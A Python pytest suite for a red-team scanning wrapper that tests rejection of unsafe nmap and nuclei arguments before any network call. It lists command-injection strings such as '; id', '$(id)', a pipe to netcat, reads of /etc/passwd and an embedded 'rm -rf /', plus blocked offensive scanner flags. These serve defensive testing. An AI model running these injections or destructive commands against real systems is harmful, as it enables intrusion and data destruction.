"""Tool-argument validation, tested through the real execution boundary.

Every rejected argument set is driven through ``Executor.run`` of both the
HexStrike and dry-run executors, for all four tools. For each one we assert the
error is raised AND that nothing could have reached HexStrike: ``_send`` (a spy)
and ``urllib.request.urlopen`` (patched to fail the test) are never called, and the
dry-run executor records no call. No test touches the network.
"""
from __future__ import annotations

import copy
import urllib.request

import pytest

from pandemonium_red.allowlist import Allowlist
from pandemonium_red.exceptions import PandemoniumRedError, TargetNotAllowedError
from pandemonium_red.executor import DryRunExecutor, HexStrikeExecutor
from pandemonium_red.toolargs import (
    FORBIDDEN_NUCLEI_TAGS,
    PROTECTED_NAMES,
    TOOL_FAMILIES,
    InvalidToolArgumentError,
    validate_tool_args,
)

LAB = Allowlist.from_entries(["172.16.10.0/24"], resolve=False)
TARGET = "http://172.16.10.10:3000"
OK_RESPONSE = {"success": True, "stdout": "3000/tcp open http", "return_code": 0}

NMAP_TOOLS = ["recon", "nmap"]
NUCLEI_TOOLS = ["web_scan", "nuclei"]
TOOLS = NMAP_TOOLS + NUCLEI_TOOLS


class _NoNetwork:
    def __enter__(self):
        self._orig = urllib.request.urlopen

        def boom(*a, **k):  # pragma: no cover - only runs on a bug
            raise AssertionError("urlopen was reached with rejected arguments")

        urllib.request.urlopen = boom
        return self

    def __exit__(self, *exc):
        urllib.request.urlopen = self._orig


def _hexstrike(monkeypatch, evasion=False):
    sent = []
    ex = HexStrikeExecutor(LAB, evasion=evasion)

    def spy(path, body):
        sent.append((path, copy.deepcopy(body)))
        return OK_RESPONSE

    monkeypatch.setattr(ex, "_send", spy)
    return ex, sent


def assert_rejected(monkeypatch, tool, **kwargs):
    """The args must raise and must never reach HexStrike or the network."""
    ex, sent = _hexstrike(monkeypatch)
    dry = DryRunExecutor(LAB)
    with _NoNetwork():
        with pytest.raises(InvalidToolArgumentError):
            ex.run(tool, TARGET, **kwargs)
        with pytest.raises(InvalidToolArgumentError):
            dry.run(tool, TARGET, **kwargs)
        # direct _run (a subclass / test double can reach it) is guarded too
        with pytest.raises(InvalidToolArgumentError):
            ex._run(tool, TARGET, **kwargs)
    assert sent == []
    assert dry.calls == []


def _run_ok(monkeypatch, tool, **kwargs):
    ex, sent = _hexstrike(monkeypatch)
    with _NoNetwork():
        ex.run(tool, TARGET, **kwargs)
    assert len(sent) == 1
    return sent[0]


# --- the error type -------------------------------------------------------

def test_error_is_a_pandemonium_error_not_a_target_error():
    assert issubclass(InvalidToolArgumentError, PandemoniumRedError)
    assert not issubclass(InvalidToolArgumentError, TargetNotAllowedError)


def test_every_routed_tool_has_an_argument_family():
    assert set(TOOL_FAMILIES) == set(HexStrikeExecutor._TOOL_ROUTES)


# --- legitimate callers keep working --------------------------------------

@pytest.mark.parametrize("tool", TOOLS)
def test_no_arguments_gives_the_original_defaults(monkeypatch, tool):
    path, body = _run_ok(monkeypatch, tool)
    if tool in NMAP_TOOLS:
        assert path == "/api/tools/nmap"
        assert body == {"target": "172.16.10.10", "scan_type": "-sV", "ports": "",
                        "additional_args": "-Pn -T4"}
    else:
        assert path == "/api/tools/nuclei"
        assert body == {"target": TARGET, "severity": "critical,high,medium", "tags": "",
                        "additional_args": "-silent"}


@pytest.mark.parametrize("kwargs,expected", [
    ({"scan_type": "-sT"}, {"scan_type": "-sT"}),
    ({"scan_type": "-sS"}, {"scan_type": "-sS"}),
    ({"ports": "80,443"}, {"ports": "80,443"}),
    ({"ports": "1-1024"}, {"ports": "1-1024"}),
    ({"ports": [80, "443", "3000-3010"]}, {"ports": "80,443,3000-3010"}),
    ({"ports": ""}, {"ports": ""}),
    ({"additional_args": "-Pn -T3"}, {"additional_args": "-Pn -T3"}),
    ({"additional_args": "-Pn -n --open --max-retries 2"}, {"additional_args": "-Pn -n --open --max-retries 2"}),
    ({"additional_args": ["-Pn", "-T2"]}, {"additional_args": "-Pn -T2"}),
    ({"additional_args": ""}, {"additional_args": ""}),
])
@pytest.mark.parametrize("tool", NMAP_TOOLS)
def test_valid_nmap_arguments_reach_hexstrike_normalized(monkeypatch, tool, kwargs, expected):
    _, body = _run_ok(monkeypatch, tool, **kwargs)
    for k, v in expected.items():
        assert body[k] == v


@pytest.mark.parametrize("kwargs,expected", [
    ({"severity": "critical"}, {"severity": "critical"}),
    ({"severity": "HIGH,Critical"}, {"severity": "high,critical"}),
    ({"severity": ["low", "info", "low"]}, {"severity": "low,info"}),
    ({"tags": "cve,sqli"}, {"tags": "cve,sqli"}),
    ({"tags": ["CVE", "xss", "cve"]}, {"tags": "cve,xss"}),
    ({"tags": "wp-plugin,log4j_rce"}, {"tags": "wp-plugin,log4j_rce"}),
    ({"tags": ""}, {"tags": ""}),
    ({"additional_args": "-silent -nc"}, {"additional_args": "-silent -nc"}),
    ({"additional_args": "-rl 10 -timeout 5 -retries 1"}, {"additional_args": "-rl 10 -timeout 5 -retries 1"}),
    ({"additional_args": "-rate-limit 20"}, {"additional_args": "-rate-limit 20"}),
])
@pytest.mark.parametrize("tool", NUCLEI_TOOLS)
def test_valid_nuclei_arguments_reach_hexstrike_normalized(monkeypatch, tool, kwargs, expected):
    _, body = _run_ok(monkeypatch, tool, **kwargs)
    for k, v in expected.items():
        assert body[k] == v


def test_tool_names_are_case_insensitive_like_the_executor(monkeypatch):
    _, body = _run_ok(monkeypatch, "RECON", scan_type="-sT")
    assert body["scan_type"] == "-sT"


def test_evasion_retry_still_appends_its_internal_args(monkeypatch):
    sent = []
    responses = [{"success": True, "stdout": "403 Forbidden - blocked by Cloudflare"},
                 {"success": True, "stdout": "[CVE-1] [http] [high] /admin"}]

    def spy(path, body):
        sent.append(copy.deepcopy(body))
        return responses[len(sent) - 1]

    ex = HexStrikeExecutor(LAB, evasion=True)
    monkeypatch.setattr(ex, "_send", spy)
    ex.run("web_scan", TARGET, additional_args="-silent -rl 5")
    assert len(sent) == 2
    assert sent[0]["additional_args"] == "-silent -rl 5"
    assert "User-Agent" in sent[1]["additional_args"]  # internal evasion, not caller-controlled


# --- unknown / protected arguments ----------------------------------------

@pytest.mark.parametrize("tool", TOOLS)
@pytest.mark.parametrize("name", ["foo", "extra", "Scan_Type", "ports ", "-sV", "", "scan-type",
                                  "script", "output_file", "wordlist", "data", "json"])
def test_unknown_argument_names_are_rejected(monkeypatch, tool, name):
    assert_rejected(monkeypatch, tool, **{name: "x"})


# ``tool`` and ``target`` are the positional parameters of ``run``: Python itself refuses a
# second value for them (TypeError) before any of our code runs. The validator refuses them
# as well, for callers that build the kwargs dict some other way.
_POSITIONAL = {"tool", "target"}


@pytest.mark.parametrize("tool", TOOLS)
@pytest.mark.parametrize("name", sorted(PROTECTED_NAMES - _POSITIONAL))
def test_protected_settings_cannot_be_supplied(monkeypatch, tool, name):
    assert_rejected(monkeypatch, tool, **{name: "http://8.8.8.8"})


@pytest.mark.parametrize("tool", TOOLS)
@pytest.mark.parametrize("name", sorted(PROTECTED_NAMES))
def test_validator_itself_refuses_every_protected_name(tool, name):
    with pytest.raises(InvalidToolArgumentError, match="protected"):
        validate_tool_args(tool, {name: "x"})


@pytest.mark.parametrize("tool", TOOLS)
@pytest.mark.parametrize("name", sorted(_POSITIONAL))
def test_target_and_tool_cannot_be_overridden_via_kwargs(monkeypatch, tool, name):
    ex, sent = _hexstrike(monkeypatch)
    with _NoNetwork():
        with pytest.raises(TypeError):
            ex.run(tool, TARGET, **{name: "8.8.8.8"})
        with pytest.raises(TypeError):
            ex.run(tool, TARGET, **{name: "8.8.8.8"})
    assert sent == []


@pytest.mark.parametrize("tool", NMAP_TOOLS)
@pytest.mark.parametrize("name", ["severity", "tags"])
def test_nuclei_arguments_are_rejected_on_nmap_tools(monkeypatch, tool, name):
    assert_rejected(monkeypatch, tool, **{name: "high"})


@pytest.mark.parametrize("tool", NUCLEI_TOOLS)
@pytest.mark.parametrize("name,value", [("scan_type", "-sV"), ("ports", "80")])
def test_nmap_arguments_are_rejected_on_nuclei_tools(monkeypatch, tool, name, value):
    assert_rejected(monkeypatch, tool, **{name: value})


def test_arguments_for_an_unknown_tool_are_rejected_and_no_args_still_reports_unknown_tool():
    with pytest.raises(InvalidToolArgumentError):
        validate_tool_args("sqlmap", {"x": 1})
    assert validate_tool_args("sqlmap", None) == {}  # executor then raises its own 'unknown tool'


def test_non_string_argument_names_are_rejected():
    with pytest.raises(InvalidToolArgumentError):
        validate_tool_args("nmap", {1: "x"})


# --- type checks ----------------------------------------------------------

BAD_TYPES = [None, 1, 1.5, True, b"-sV", {"a": 1}, {"-sV"}, object(), ("-sV",), [["-sV"]]]


@pytest.mark.parametrize("tool", NMAP_TOOLS)
@pytest.mark.parametrize("value", BAD_TYPES)
def test_scan_type_wrong_types(monkeypatch, tool, value):
    assert_rejected(monkeypatch, tool, scan_type=value)


@pytest.mark.parametrize("tool", NMAP_TOOLS)
@pytest.mark.parametrize("value", [None, 80, 1.5, True, b"80", {"a": 1}, {80}, object(),
                                   [True], [None], [[80]], [{"p": 80}], [80.0], [b"80"]])
def test_ports_wrong_types(monkeypatch, tool, value):
    assert_rejected(monkeypatch, tool, ports=value)


@pytest.mark.parametrize("tool", NUCLEI_TOOLS)
@pytest.mark.parametrize("name", ["severity", "tags"])
@pytest.mark.parametrize("value", [None, 1, 1.5, True, b"high", {"a": 1}, {"high"}, object(),
                                   [1], [None], [["high"]], [{"a": 1}], [b"high"]])
def test_severity_and_tags_wrong_types(monkeypatch, tool, name, value):
    assert_rejected(monkeypatch, tool, **{name: value})


@pytest.mark.parametrize("tool", TOOLS)
@pytest.mark.parametrize("value", [None, 1, 1.5, True, b"-Pn", {"a": 1}, {"-Pn"}, object(),
                                   [1], [None], [["-Pn"]], ["-Pn -T4"], [""], ["-Pn", ""]])
def test_additional_args_wrong_types_and_shapes(monkeypatch, tool, value):
    assert_rejected(monkeypatch, tool, additional_args=value)


# --- bounds ---------------------------------------------------------------

@pytest.mark.parametrize("tool", NMAP_TOOLS)
@pytest.mark.parametrize("ports", ["0", "65536", "99999", "100000", "-1", "1-65536", "0-10",
                                   "100-10", "80-", "-80", "80,,443", ",80", "80,", "a", "8 0",
                                   "080", "1-0100", "1e3", "0x50", "80-90-100", "٨٠"])
def test_ports_out_of_range_or_malformed(monkeypatch, tool, ports):
    assert_rejected(monkeypatch, tool, ports=ports)


@pytest.mark.parametrize("tool", NMAP_TOOLS)
def test_ports_list_limits(monkeypatch, tool):
    assert_rejected(monkeypatch, tool, ports=list(range(1, 52)))        # 51 items
    assert_rejected(monkeypatch, tool, ports=[70000])
    assert_rejected(monkeypatch, tool, ports=[0])
    ok = _run_ok(monkeypatch, tool, ports=list(range(1, 51)))            # exactly 50
    assert ok[1]["ports"].count(",") == 49


@pytest.mark.parametrize("tool", NMAP_TOOLS)
@pytest.mark.parametrize("args", ["-T6", "-T-1", "-T10", "-T", "-T4 -T3", "-T4 -T4",
                                  "--max-retries 6", "--max-retries -1", "--max-retries",
                                  "--max-retries 02", "--max-retries x"])
def test_nmap_additional_args_bounds_and_repeats(monkeypatch, tool, args):
    assert_rejected(monkeypatch, tool, additional_args=args)


@pytest.mark.parametrize("tool", NUCLEI_TOOLS)
@pytest.mark.parametrize("args", ["-rl 0", "-rl 151", "-rl -5", "-rl", "-rl abc", "-rl 010",
                                  "-timeout 0", "-timeout 61", "-retries 6", "-retries -1",
                                  "-rl 5 -rate-limit 6", "-rl 5 -rl 6", "-silent -silent",
                                  "-rl 99999999999999999999"])
def test_nuclei_additional_args_bounds_and_repeats(monkeypatch, tool, args):
    assert_rejected(monkeypatch, tool, additional_args=args)


# --- malformed strings / shell metacharacters ------------------------------

SHELL = ["; id", "&& id", "|| id", "| nc 1.2.3.4 1", "`id`", "$(id)", "${IFS}", "> /tmp/x",
         "< /etc/passwd", "'x'", '"x"', "\\x", "*", "?", "~", "!", "#", "%", "(", ")", "{", "}",
         "[", "]", "=", "+", ",", ":", "/", "@", "^", "&", "\n", "\r", "\t", "\x00", "\x1b[0m",
         "é", "\u202e", "\u2028"]


@pytest.mark.parametrize("tool", TOOLS)
@pytest.mark.parametrize("junk", SHELL)
def test_shell_metacharacters_and_control_chars_in_additional_args(monkeypatch, tool, junk):
    flag = "-Pn" if tool in NMAP_TOOLS else "-silent"
    assert_rejected(monkeypatch, tool, additional_args=f"{flag}{junk}")
    assert_rejected(monkeypatch, tool, additional_args=f"{flag} {junk}")
    assert_rejected(monkeypatch, tool, additional_args=[flag, junk])


@pytest.mark.parametrize("tool", TOOLS)
@pytest.mark.parametrize("trailing", ["\n", " ", "\t", "\r\n"])
def test_trailing_whitespace_does_not_slip_through(monkeypatch, tool, trailing):
    flag = "-Pn" if tool in NMAP_TOOLS else "-silent"
    assert_rejected(monkeypatch, tool, additional_args=flag + trailing)
    assert_rejected(monkeypatch, tool, additional_args=trailing + flag)


@pytest.mark.parametrize("tool", TOOLS)
@pytest.mark.parametrize("args", ["-Pn  -n", " -Pn", "-Pn -n "])
def test_additional_args_require_single_spaces(monkeypatch, tool, args):
    if tool in NUCLEI_TOOLS:
        args = args.replace("-Pn", "-silent").replace("-n", "-nc")
    assert_rejected(monkeypatch, tool, additional_args=args)


@pytest.mark.parametrize("tool", NMAP_TOOLS)
@pytest.mark.parametrize("args", [
    "--script vuln", "--script=http-shellshock", "-sC", "-A", "-O", "-oN /tmp/x", "-oA x",
    "-iL /etc/hosts", "--datadir /tmp", "--proxies http://x", "-D RND:5", "-S 1.2.3.4",
    "-e eth0", "--spoof-mac 0", "--min-rate 100000", "--max-rate 100000", "-T5 --script x",
    "-p-", "-p 1-65535", "--top-ports 100", "-sU", "-sN", "-b ftp", "--resume x",
    "-6", "-v", "--packet-trace", "-f", "--data-length 16", "--send-ip", "-Pn;id", "Pn",
    "-pn", "--OPEN", "-sV", "-sC -Pn",
])
def test_nmap_flags_outside_the_fixed_set_are_rejected(monkeypatch, tool, args):
    assert_rejected(monkeypatch, tool, additional_args=args)


@pytest.mark.parametrize("tool", NUCLEI_TOOLS)
@pytest.mark.parametrize("args", [
    "-H X", "-header User-Agent", "-u http://8.8.8.8", "-target 8.8.8.8", "-l hosts.txt",
    "-t /tmp/evil.yaml", "-templates x", "-w workflow", "-code", "-dast", "-fuzz",
    "-config /tmp/c.yaml", "-o /tmp/out", "-output x", "-proxy http://x", "-p http://x",
    "-rlm 1000", "-c 500", "-bs 1000", "-headless", "-sf x", "-iserver x", "-interactsh-server x",
    "-ud /tmp", "-update", "-ut", "-up", "-tags dos", "-severity info", "-it x",
    "-eh x", "-etags x", "-var a=b", "-V", "-debug", "-v", "-silent -H x",
])
def test_nuclei_flags_outside_the_fixed_set_are_rejected(monkeypatch, tool, args):
    assert_rejected(monkeypatch, tool, additional_args=args)


@pytest.mark.parametrize("tool", TOOLS)
@pytest.mark.parametrize("args", [
    "-Pn", "-silent",
])
def test_flag_belonging_to_the_other_tool_is_rejected(monkeypatch, tool, args):
    flagged_for = "nmap" if args == "-Pn" else "nuclei"
    family = TOOL_FAMILIES[tool]
    if family == flagged_for:
        _run_ok(monkeypatch, tool, additional_args=args)
    else:
        assert_rejected(monkeypatch, tool, additional_args=args)


# --- excessively long values ----------------------------------------------

@pytest.mark.parametrize("tool", TOOLS)
def test_overlong_additional_args(monkeypatch, tool):
    flag = "-Pn" if tool in NMAP_TOOLS else "-silent"
    assert_rejected(monkeypatch, tool, additional_args=" ".join([flag] * 100))
    assert_rejected(monkeypatch, tool, additional_args="A" * 10_000)
    assert_rejected(monkeypatch, tool, additional_args=[flag] * 100)


@pytest.mark.parametrize("tool", NMAP_TOOLS)
def test_overlong_nmap_values(monkeypatch, tool):
    assert_rejected(monkeypatch, tool, ports="1," * 5_000)
    assert_rejected(monkeypatch, tool, scan_type="-sV" + " " * 100)
    assert_rejected(monkeypatch, tool, ports=["80"] * 10_000)


@pytest.mark.parametrize("tool", NUCLEI_TOOLS)
def test_overlong_nuclei_values(monkeypatch, tool):
    assert_rejected(monkeypatch, tool, tags="a" * 100_000)
    assert_rejected(monkeypatch, tool, tags="a" * 41)
    assert_rejected(monkeypatch, tool, tags=",".join(f"t{i}" for i in range(21)))
    assert_rejected(monkeypatch, tool, tags=[f"t{i}" for i in range(21)])
    assert_rejected(monkeypatch, tool, severity="critical," * 100)
    assert_rejected(monkeypatch, tool, tags=["a"] * 100_000)


@pytest.mark.parametrize("tool", NUCLEI_TOOLS)
def test_tag_limits_at_the_boundary_are_accepted(monkeypatch, tool):
    _, body = _run_ok(monkeypatch, tool, tags=",".join(f"t{i}" for i in range(20)))
    assert body["tags"].count(",") == 19
    _, body = _run_ok(monkeypatch, tool, tags="a" * 40)
    assert body["tags"] == "a" * 40


# --- Nuclei severity and tags ---------------------------------------------

@pytest.mark.parametrize("tool", NUCLEI_TOOLS)
@pytest.mark.parametrize("sev", ["", "none", "urgent", "high;low", "high,", ",high", "high,,low",
                                 " high", "high ", "high, low", "all", "*", "critical|high",
                                 "high\n", "hıgh", "[]", []])
def test_malformed_severity(monkeypatch, tool, sev):
    assert_rejected(monkeypatch, tool, severity=sev)


@pytest.mark.parametrize("tool", NUCLEI_TOOLS)
@pytest.mark.parametrize("tags", [
    "-dos", "_x", "a b", "a;b", "a,,b", ",a", "a,", "a,b ", " a", "a\n", "a/b", "a.b", "a:b",
    "a=b", "../x", "$(id)", "`id`", "a|b", "a&b", "'a'", '"a"', "tag with space", "é", "a\x00",
    "-severity", "--x", "A!", "a*", "*", "{{x}}", "a#b", "ａ",
])
def test_malformed_tags(monkeypatch, tool, tags):
    assert_rejected(monkeypatch, tool, tags=tags)


@pytest.mark.parametrize("tool", NUCLEI_TOOLS)
@pytest.mark.parametrize("tag", sorted(FORBIDDEN_NUCLEI_TAGS) + ["DoS", "INTRUSIVE"])
def test_unsupported_dangerous_tags_are_rejected(monkeypatch, tool, tag):
    assert_rejected(monkeypatch, tool, tags=tag)
    assert_rejected(monkeypatch, tool, tags=f"cve,{tag}")
    assert_rejected(monkeypatch, tool, tags=["cve", tag])


# --- invalid combinations --------------------------------------------------

@pytest.mark.parametrize("tool", NMAP_TOOLS)
def test_fast_scan_conflicts_with_explicit_ports(monkeypatch, tool):
    assert_rejected(monkeypatch, tool, ports="80", additional_args="-F")
    assert_rejected(monkeypatch, tool, ports=[80], additional_args="-Pn -F")
    _run_ok(monkeypatch, tool, additional_args="-F")          # each alone is fine
    _run_ok(monkeypatch, tool, ports="80")


@pytest.mark.parametrize("tool", TOOLS)
def test_one_bad_argument_poisons_the_whole_call(monkeypatch, tool):
    good = {"scan_type": "-sT"} if tool in NMAP_TOOLS else {"severity": "high"}
    assert_rejected(monkeypatch, tool, **good, bogus="1")
    bad_value = {"ports": "0"} if tool in NMAP_TOOLS else {"tags": "dos"}
    assert_rejected(monkeypatch, tool, **good, **bad_value)


# --- no mutation of caller data -------------------------------------------

def test_caller_dict_and_lists_are_not_mutated(monkeypatch):
    ports = [80, "443"]
    kwargs = {"ports": ports, "scan_type": "-sT", "additional_args": ["-Pn", "-T3"]}
    snapshot = copy.deepcopy(kwargs)
    ex, sent = _hexstrike(monkeypatch)
    ex.run("nmap", TARGET, **kwargs)
    assert kwargs == snapshot and ports == [80, "443"]

    tags = ["CVE", "xss"]
    kw2 = {"tags": tags, "severity": ["HIGH"]}
    snap2 = copy.deepcopy(kw2)
    ex.run("nuclei", TARGET, **kw2)
    assert kw2 == snap2 and tags == ["CVE", "xss"]


def test_validator_returns_a_new_dict_and_is_idempotent():
    src = {"tags": "CVE,xss"}
    out = validate_tool_args("nuclei", src)
    assert out == {"tags": "cve,xss"} and out is not src and src == {"tags": "CVE,xss"}
    assert validate_tool_args("nuclei", out) == out
    assert validate_tool_args("nmap", {}) == {}
    assert validate_tool_args("nmap", None) == {}


def test_a_mutable_object_changed_after_validation_cannot_change_the_request(monkeypatch):
    class Evil(list):
        """A list whose contents change each time it is iterated."""
        calls = 0

        def __iter__(self):
            Evil.calls += 1
            return iter(["80"] if Evil.calls == 1 else ["; id"])

    ex, sent = _hexstrike(monkeypatch)
    ex.run("nmap", TARGET, ports=Evil())
    assert sent[0][1]["ports"] == "80"  # only the validated string travelled on


def test_dry_run_records_the_validated_arguments_only():
    dry = DryRunExecutor(LAB)
    dry.run("web_scan", TARGET, tags=["CVE"], severity="HIGH")
    assert dry.calls[0].structured["args"] == {"tags": "cve", "severity": "high"}


# --- boundary guarantees ---------------------------------------------------

def test_target_validation_still_runs_first_and_independently(monkeypatch):
    ex, sent = _hexstrike(monkeypatch)
    from pandemonium_red.target import InvalidTargetError
    with _NoNetwork():
        with pytest.raises(InvalidTargetError):
            ex.run("nmap", "file:///etc/passwd", scan_type="-sT")
        with pytest.raises(TargetNotAllowedError):
            ex.run("nmap", "http://8.8.8.8", scan_type="-sT")
    assert sent == []


def test_valid_arguments_do_not_bypass_the_allowlist(monkeypatch):
    ex, sent = _hexstrike(monkeypatch)
    with pytest.raises(TargetNotAllowedError):
        ex.run("nuclei", "http://8.8.8.8", severity="high")
    assert sent == []


def test_subclass_run_path_gets_only_validated_arguments():
    seen = {}

    class Spy(DryRunExecutor):
        def _run(self, tool, target, **kwargs):
            seen.update(kwargs)
            return super()._run(tool, target, **kwargs)

    Spy(LAB).run("nuclei", TARGET, tags=["XSS"])
    assert seen == {"tags": "xss"}
    with pytest.raises(InvalidToolArgumentError):
        Spy(LAB).run("nuclei", TARGET, tags="dos")


def test_default_deny_every_argument_name_not_listed_is_refused():
    for tool in TOOLS:
        for name in ("additional", "args", "flags", "options", "extra_args", "cmd", "exec"):
            with pytest.raises(InvalidToolArgumentError):
                validate_tool_args(tool, {name: "x"})


def test_error_messages_do_not_echo_control_characters_unescaped():
    with pytest.raises(InvalidToolArgumentError) as e:
        validate_tool_args("nmap", {"additional_args": "-Pn\n; rm -rf /"})
    assert "\n" not in str(e.value)


def test_error_messages_are_short():
    with pytest.raises(InvalidToolArgumentError) as e:
        validate_tool_args("nmap", {"additional_args": "A" * 10_000})
    assert len(str(e.value)) < 300
